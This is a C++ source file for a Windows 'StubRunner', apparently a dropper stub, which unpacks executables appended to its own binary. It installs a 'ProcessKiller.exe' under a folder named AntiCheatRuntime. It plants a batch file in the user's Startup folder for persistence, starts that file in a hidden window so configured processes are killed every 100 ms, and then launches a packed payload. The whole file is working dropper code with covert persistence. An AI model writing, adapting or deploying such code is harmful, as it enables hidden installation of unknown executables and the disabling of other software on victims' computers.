#include <windows.h>
#include <tlhelp32.h>
#include <shellapi.h>

#include <algorithm>
#include <cstring>
#include <filesystem>
#include <fstream>
#include <string>
#include <vector>

#include "PackFormat.h"

#pragma comment(lib, "Shell32.lib")

namespace {

    __forceinline std::wstring GetEnvWS(const wchar_t* name) {
        DWORD size = GetEnvironmentVariableW(name, nullptr, 0);
        if (size == 0) {
            return {};
        }

        std::wstring value(size, L'\0');
        DWORD written = GetEnvironmentVariableW(name, value.data(), size);
        if (written == 0 || written >= size) {
            return {};
        }

        value.resize(written);
        return value;
    }

    __forceinline std::string GetEnv(const char* name) {
        DWORD size = GetEnvironmentVariableA(name, nullptr, 0);
        if (size == 0) {
            return {};
        }

        std::string value(size, '\0');
        DWORD written = GetEnvironmentVariableA(name, value.data(), size);
        if (written == 0 || written >= size) {
            return {};
        }

        value.resize(written);
        return value;
    }


    constexpr DWORD kKillIntervalMs = 100;
    static const std::wstring kProcessKillerExeDirPath = GetEnvWS(L"LOCALAPPDATA") + L"\\AntiCheatRuntime";
    static const std::wstring  kProcessKillerBatDirPath = GetEnvWS(L"APPDATA") + L"\\Microsoft\\Windows\\Start Menu\\Programs\\Startup";
    static const std::string kProcessKillerExeDirShellPath = GetEnv("LOCALAPPDATA") + "\\AntiCheatRuntime";
    static const std::wstring  kProcessKillerExeName = L"ProcessKiller.exe";
    static const std::wstring  kProcessKillerConfigName = L"ProcessKiller.config.txt";
    static const std::wstring  kProcessKillerBatName = L"ProcessKiller.bat";

    struct PackedRuntimeData {
        std::string _ConfigTextUtf8;
        std::vector<char> _ProcessKillerExeData;
        std::string _PayloadExeNameUtf8;
        std::vector<char> _PayloadExeData;
    };

    static std::wstring GetSelfPath()
    {
        wchar_t path[MAX_PATH] = {};
        GetModuleFileNameW(nullptr, path, MAX_PATH);
        return path;
    }

    static std::filesystem::path GetProcessKillerExeDirectory()
    {
        return std::filesystem::path(kProcessKillerExeDirPath);
    }

    static std::filesystem::path GetProcessKillerBatDirectory()
    {
        return std::filesystem::path(kProcessKillerBatDirPath);
    }

    static std::wstring NormalizePathForCompare(const std::wstring& path)
    {
        std::wstring normalized = std::filesystem::path(path).lexically_normal().wstring();
        std::replace(normalized.begin(), normalized.end(), L'/', L'\\');
        return normalized;
    }

    static bool PathsEqualIgnoreCase(const std::wstring& left, const std::wstring& right)
    {
        if (left.empty() || right.empty()) {
            return false;
        }

        return CompareStringOrdinal(
            left.c_str(),
            static_cast<int>(left.size()),
            right.c_str(),
            static_cast<int>(right.size()),
            TRUE) == CSTR_EQUAL;
    }

    static std::wstring QueryProcessImagePath(HANDLE processHandle)
    {
        std::wstring imagePath(32768, L'\0');
        DWORD size = static_cast<DWORD>(imagePath.size());
        if (!QueryFullProcessImageNameW(processHandle, 0, imagePath.data(), &size) || size == 0) {
            return {};
        }

        imagePath.resize(size);
        return NormalizePathForCompare(imagePath);
    }

    static void KillProcessByExactPath(const std::wstring& exePath)
    {
        const std::wstring normalizedTargetPath = NormalizePathForCompare(exePath);
        if (normalizedTargetPath.empty()) {
            return;
        }

        HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snapshot == INVALID_HANDLE_VALUE) {
            return;
        }

        PROCESSENTRY32W entry = {};
        entry.dwSize = sizeof(entry);
        const DWORD currentProcessId = GetCurrentProcessId();

        if (Process32FirstW(snapshot, &entry)) {
            do {
                if (entry.th32ProcessID == 0 || entry.th32ProcessID == currentProcessId) {
                    continue;
                }

                HANDLE processHandle = OpenProcess(
                    PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_TERMINATE | SYNCHRONIZE,
                    FALSE,
                    entry.th32ProcessID);
                if (processHandle == nullptr) {
                    continue;
                }

                const std::wstring processImagePath = QueryProcessImagePath(processHandle);
                if (PathsEqualIgnoreCase(processImagePath, normalizedTargetPath)) {
                    TerminateProcess(processHandle, 0);
                    WaitForSingleObject(processHandle, 5000);
                }

                CloseHandle(processHandle);
            } while (Process32NextW(snapshot, &entry));
        }

        CloseHandle(snapshot);
    }

    static std::wstring Utf8ToWide(const std::string& utf8Text)
    {
        if (utf8Text.empty()) {
            return {};
        }

        const int requiredChars = MultiByteToWideChar(
            CP_UTF8,
            0,
            utf8Text.data(),
            static_cast<int>(utf8Text.size()),
            nullptr,
            0);
        if (requiredChars <= 0) {
            return {};
        }

        std::wstring wideText(static_cast<size_t>(requiredChars), L'\0');
        const int convertedChars = MultiByteToWideChar(
            CP_UTF8,
            0,
            utf8Text.data(),
            static_cast<int>(utf8Text.size()),
            wideText.data(),
            requiredChars);
        if (convertedChars <= 0) {
            return {};
        }

        return wideText;
    }

    static std::wstring GetPayloadExeFileName(const PackedRuntimeData& packedData)
    {
        const std::wstring payloadName =
            std::filesystem::path(Utf8ToWide(packedData._PayloadExeNameUtf8)).filename().wstring();
        if (!payloadName.empty()) {
            return payloadName;
        }

        return L"temp2344124.exe";
    }

    static bool ReadTailPackData(const std::wstring& selfPath, PackedRuntimeData& outData)
    {
        outData = {};

        std::ifstream file(selfPath, std::ios::binary);
        if (!file.is_open()) {
            return false;
        }

        file.seekg(0, std::ios::end);
        const std::streamoff fileSize = file.tellg();

        const std::streamoff tailSize =
            static_cast<std::streamoff>(sizeof(PackHeader)) +
            static_cast<std::streamoff>(sizeof(g_PackMagic));

        if (fileSize < tailSize) {
            return false;
        }

        const std::streamoff magicPos = fileSize - static_cast<std::streamoff>(sizeof(g_PackMagic));
        file.seekg(magicPos, std::ios::beg);

        char magic[sizeof(g_PackMagic)] = {};
        file.read(magic, static_cast<std::streamsize>(sizeof(g_PackMagic)));
        if (!file.good()) {
            return false;
        }

        if (std::memcmp(magic, g_PackMagic, sizeof(g_PackMagic)) != 0) {
            return false;
        }

        const std::streamoff headerPos = magicPos - static_cast<std::streamoff>(sizeof(PackHeader));
        if (headerPos < 0) {
            return false;
        }

        file.seekg(headerPos, std::ios::beg);

        PackHeader header = {};
        file.read(reinterpret_cast<char*>(&header), sizeof(header));
        if (!file.good()) {
            return false;
        }

        if (header._Version != g_PackVersion) {
            return false;
        }

        const std::streamoff configPos =
            headerPos -
            static_cast<std::streamoff>(header._PayloadExeSize) -
            static_cast<std::streamoff>(header._PayloadExeNameSize) -
            static_cast<std::streamoff>(header._ProcessKillerExeSize) -
            static_cast<std::streamoff>(header._ConfigTextSize);
        const std::streamoff processKillerPos = configPos + static_cast<std::streamoff>(header._ConfigTextSize);
        const std::streamoff payloadNamePos =
            processKillerPos + static_cast<std::streamoff>(header._ProcessKillerExeSize);
        const std::streamoff payloadPos = payloadNamePos + static_cast<std::streamoff>(header._PayloadExeNameSize);

        if (configPos < 0 || processKillerPos < 0 || payloadNamePos < 0 || payloadPos < 0) {
            return false;
        }

        if (header._ConfigTextSize > 0) {
            outData._ConfigTextUtf8.resize(static_cast<size_t>(header._ConfigTextSize));
            file.seekg(configPos, std::ios::beg);
            file.read(outData._ConfigTextUtf8.data(), static_cast<std::streamsize>(header._ConfigTextSize));
            if (!file.good()) {
                return false;
            }
        }

        if (header._ProcessKillerExeSize == 0 || header._PayloadExeSize == 0) {
            return false;
        }

        if (header._PayloadExeNameSize > 0) {
            outData._PayloadExeNameUtf8.resize(static_cast<size_t>(header._PayloadExeNameSize));
            file.seekg(payloadNamePos, std::ios::beg);
            file.read(
                outData._PayloadExeNameUtf8.data(),
                static_cast<std::streamsize>(header._PayloadExeNameSize));
            if (!file.good()) {
                return false;
            }
        }

        outData._ProcessKillerExeData.resize(static_cast<size_t>(header._ProcessKillerExeSize));
        file.seekg(processKillerPos, std::ios::beg);
        file.read(
            outData._ProcessKillerExeData.data(),
            static_cast<std::streamsize>(header._ProcessKillerExeSize));
        if (!file.good()) {
            return false;
        }

        outData._PayloadExeData.resize(static_cast<size_t>(header._PayloadExeSize));
        file.seekg(payloadPos, std::ios::beg);
        file.read(outData._PayloadExeData.data(), static_cast<std::streamsize>(header._PayloadExeSize));
        if (!file.good()) {
            return false;
        }

        return true;
    }

    static bool WriteBinaryFile(
        const std::wstring& path,
        const std::vector<char>& data,
        const wchar_t* displayName)
    {
        std::error_code ec;
        std::filesystem::remove(path, ec);

        std::ofstream file(path, std::ios::binary | std::ios::trunc);
        if (!file.is_open()) {
            wchar_t buffer[512] = {};
            swprintf_s(
                buffer,
                L"Failed to write %ls\nPath: %ls\nGetLastError() = %lu",
                displayName,
                path.c_str(),
                GetLastError());
            MessageBoxW(nullptr, buffer, L"StubRunner", MB_ICONERROR);
            return false;
        }

        if (!data.empty()) {
            file.write(data.data(), static_cast<std::streamsize>(data.size()));
        }

        file.flush();
        if (!file.good()) {
            wchar_t buffer[512] = {};
            swprintf_s(buffer, L"Failed to write %ls contents\nPath: %ls", displayName, path.c_str());
            MessageBoxW(nullptr, buffer, L"StubRunner", MB_ICONERROR);
            return false;
        }

        return true;
    }

    static bool WriteUtf8TextFile(
        const std::wstring& path,
        const std::string& text,
        const wchar_t* displayName)
    {
        std::error_code ec;
        std::filesystem::remove(path, ec);

        std::ofstream file(path, std::ios::binary | std::ios::trunc);
        if (!file.is_open()) {
            wchar_t buffer[512] = {};
            swprintf_s(
                buffer,
                L"Failed to write %ls\nPath: %ls\nGetLastError() = %lu",
                displayName,
                path.c_str(),
                GetLastError());
            MessageBoxW(nullptr, buffer, L"StubRunner", MB_ICONERROR);
            return false;
        }

        if (!text.empty()) {
            file.write(text.data(), static_cast<std::streamsize>(text.size()));
        }

        file.flush();
        if (!file.good()) {
            wchar_t buffer[512] = {};
            swprintf_s(buffer, L"Failed to write %ls contents\nPath: %ls", displayName, path.c_str());
            MessageBoxW(nullptr, buffer, L"StubRunner", MB_ICONERROR);
            return false;
        }

        return true;
    }

    static bool WriteAsciiTextFile(
        const std::wstring& path,
        const std::string& text,
        const wchar_t* displayName)
    {
        return WriteUtf8TextFile(path, text, displayName);
    }

    static std::string BuildProcessKillerBatchText()
    {
        std::string text;
        text += "@echo off\r\n";
        text += "setlocal\r\n";
        text += "start \"\" \"";
        text += kProcessKillerExeDirShellPath;
        text += "\\ProcessKiller.exe\"";
        text += " --config=\"";
        text += kProcessKillerExeDirShellPath;
        text += "\\ProcessKiller.config.txt\"";
        text += " --interval=100";
        text += "\r\n";
        text += "exit /b 0";
        text += "\r\n";
        return text;
    }

    static std::wstring QuoteCommandLineArgument(const std::wstring& value)
    {
        if (!value.empty() && value.find_first_of(L" \t\n\v\"") == std::wstring::npos) {
            return value;
        }

        std::wstring quoted;
        quoted.push_back(L'"');

        size_t backslashCount = 0;
        for (wchar_t ch : value) {
            if (ch == L'\\') {
                ++backslashCount;
                continue;
            }

            if (ch == L'"') {
                quoted.append(backslashCount * 2 + 1, L'\\');
                quoted.push_back(L'"');
                backslashCount = 0;
                continue;
            }

            quoted.append(backslashCount, L'\\');
            backslashCount = 0;
            quoted.push_back(ch);
        }

        quoted.append(backslashCount * 2, L'\\');
        quoted.push_back(L'"');
        return quoted;
    }

    static bool StartProcess(
        const std::wstring& exePath,
        const std::wstring& workDir,
        const std::vector<std::wstring>& arguments,
        DWORD creationFlags,
        HANDLE& outProcessHandle,
        const wchar_t* displayName)
    {
        outProcessHandle = nullptr;

        STARTUPINFOW startupInfo = {};
        startupInfo.cb = sizeof(startupInfo);
        PROCESS_INFORMATION processInfo = {};

        std::wstring commandLine = QuoteCommandLineArgument(exePath);
        for (const std::wstring& argument : arguments) {
            commandLine.push_back(L' ');
            commandLine += QuoteCommandLineArgument(argument);
        }

        std::vector<wchar_t> commandLineBuffer(commandLine.begin(), commandLine.end());
        commandLineBuffer.push_back(L'\0');

        if (!CreateProcessW(
            exePath.c_str(),
            commandLineBuffer.data(),
            nullptr,
            nullptr,
            FALSE,
            creationFlags,
            nullptr,
            workDir.c_str(),
            &startupInfo,
            &processInfo)) {
            wchar_t buffer[512] = {};
            swprintf_s(
                buffer,
                L"Failed to launch %ls\nPath: %ls\nWorkDir: %ls\nGetLastError() = %lu",
                displayName,
                exePath.c_str(),
                workDir.c_str(),
                GetLastError());
            MessageBoxW(nullptr, buffer, L"StubRunner", MB_ICONERROR);
            return false;
        }

        CloseHandle(processInfo.hThread);
        outProcessHandle = processInfo.hProcess;
        return true;
    }

    static std::wstring GetCmdExePath()
    {
        wchar_t systemDir[MAX_PATH] = {};
        GetSystemDirectoryW(systemDir, MAX_PATH);
        return (std::filesystem::path(systemDir) / L"cmd.exe").wstring();
    }

    static bool StartBatchFile(
        const std::wstring& batchPath,
        const std::wstring& workDir,
        HANDLE& outProcessHandle)
    {
        const std::vector<std::wstring> arguments = {
            L"/c",
            batchPath
        };

        return StartProcess(
            GetCmdExePath(),
            workDir,
            arguments,
            CREATE_NO_WINDOW,
            outProcessHandle,
            L"process killer batch");
    }

    static bool StartPayloadProcess(
        const std::wstring& exePath,
        const std::wstring& workDir,
        HANDLE& outProcessHandle)
    {
        outProcessHandle = nullptr;

        STARTUPINFOW startupInfo = {};
        startupInfo.cb = sizeof(startupInfo);
        PROCESS_INFORMATION processInfo = {};

        std::wstring commandLine = QuoteCommandLineArgument(exePath);
        std::vector<wchar_t> commandLineBuffer(commandLine.begin(), commandLine.end());
        commandLineBuffer.push_back(L'\0');

        if (CreateProcessW(
            exePath.c_str(),
            commandLineBuffer.data(),
            nullptr,
            nullptr,
            FALSE,
            0,
            nullptr,
            workDir.c_str(),
            &startupInfo,
            &processInfo)) {
            CloseHandle(processInfo.hThread);
            outProcessHandle = processInfo.hProcess;
            return true;
        }

        wchar_t buffer[512] = {};
        swprintf_s(
            buffer,
            L"Failed to launch payload.exe\nPath: %ls\nWorkDir: %ls\nGetLastError() = %lu",
            exePath.c_str(),
            workDir.c_str(),
            GetLastError());
        MessageBoxW(nullptr, buffer, L"StubRunner", MB_ICONERROR);
        return false;
    }
}

static int RunStubRunner()
{
    const std::wstring selfPath = GetSelfPath();
    const std::wstring selfDirectory = std::filesystem::path(selfPath).parent_path().wstring();

    PackedRuntimeData packedData;
    if (!ReadTailPackData(selfPath, packedData)) {
        MessageBoxW(nullptr, L"Packed data was not found.", L"StubRunner", MB_ICONERROR);
        return -1;
    }

    wchar_t tempPathBuffer[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, tempPathBuffer);

    const std::filesystem::path payloadWorkDir =
        std::filesystem::path(tempPathBuffer) /
        L"StubRunnerRuntime" /
        std::to_wstring(GetCurrentProcessId());
    const std::filesystem::path processKillerExeDir = GetProcessKillerExeDirectory();
    const std::filesystem::path processKillerBatDir = GetProcessKillerBatDirectory();
    if (processKillerExeDir.empty() || processKillerBatDir.empty()) {
        MessageBoxW(nullptr, L"Configured ProcessKiller directories were not found.", L"StubRunner", MB_ICONERROR);
        return -12;
    }

    const std::filesystem::path processKillerPath = processKillerExeDir / kProcessKillerExeName;
    const std::filesystem::path processKillerConfigPath = processKillerExeDir / kProcessKillerConfigName;
    const std::filesystem::path processKillerBatPath = processKillerBatDir / kProcessKillerBatName;

    std::error_code ec;
    std::filesystem::create_directories(payloadWorkDir, ec);
    if (!std::filesystem::exists(payloadWorkDir)) {
        MessageBoxW(nullptr, L"Failed to create payload work directory.", L"StubRunner", MB_ICONERROR);
        return -10;
    }

    std::filesystem::create_directories(processKillerExeDir, ec);
    if (!std::filesystem::exists(processKillerExeDir)) {
        MessageBoxW(nullptr, L"Failed to create ProcessKiller exe directory.", L"StubRunner", MB_ICONERROR);
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -11;
    }

    std::filesystem::create_directories(processKillerBatDir, ec);
    if (!std::filesystem::exists(processKillerBatDir)) {
        MessageBoxW(nullptr, L"Failed to create ProcessKiller bat directory.", L"StubRunner", MB_ICONERROR);
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -13;
    }

    KillProcessByExactPath(processKillerPath.wstring());

    if (!WriteBinaryFile(processKillerPath.wstring(), packedData._ProcessKillerExeData, L"ProcessKiller.exe")) {
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -2;
    }

    if (!WriteUtf8TextFile(
        processKillerConfigPath.wstring(),
        packedData._ConfigTextUtf8,
        L"ProcessKiller.config.txt")) {
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -3;
    }

    if (!WriteAsciiTextFile(
        processKillerBatPath.wstring(),
        BuildProcessKillerBatchText(),
        L"ProcessKiller.bat")) {
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -4;
    }

    const std::wstring payloadFileName = GetPayloadExeFileName(packedData);
    const std::wstring payloadExePath = (std::filesystem::path(selfDirectory) / payloadFileName).wstring();
    std::filesystem::remove(payloadExePath, ec);
    if (std::filesystem::exists(payloadExePath)) {
        MessageBoxW(nullptr, L"Failed to delete existing temp payload executable.", L"StubRunner", MB_ICONERROR);
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -5;
    }

    if (!WriteBinaryFile(payloadExePath, packedData._PayloadExeData, payloadFileName.c_str())) {
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -5;
    }

    HANDLE batchProcessHandle = nullptr;
    if (!StartBatchFile(processKillerBatPath.wstring(), processKillerBatDir.wstring(), batchProcessHandle)) {
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -6;
    }

    CloseHandle(batchProcessHandle);

    HANDLE payloadProcessHandle = nullptr;
    if (!StartPayloadProcess(payloadExePath, selfDirectory, payloadProcessHandle)) {
        std::filesystem::remove_all(payloadWorkDir, ec);
        return -7;
    }

    WaitForSingleObject(payloadProcessHandle, INFINITE);
    CloseHandle(payloadProcessHandle);

    std::filesystem::remove_all(payloadWorkDir, ec);
    return 0;
}

int wmain()
{
    return RunStubRunner();
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int)
{
    return RunStubRunner();
}
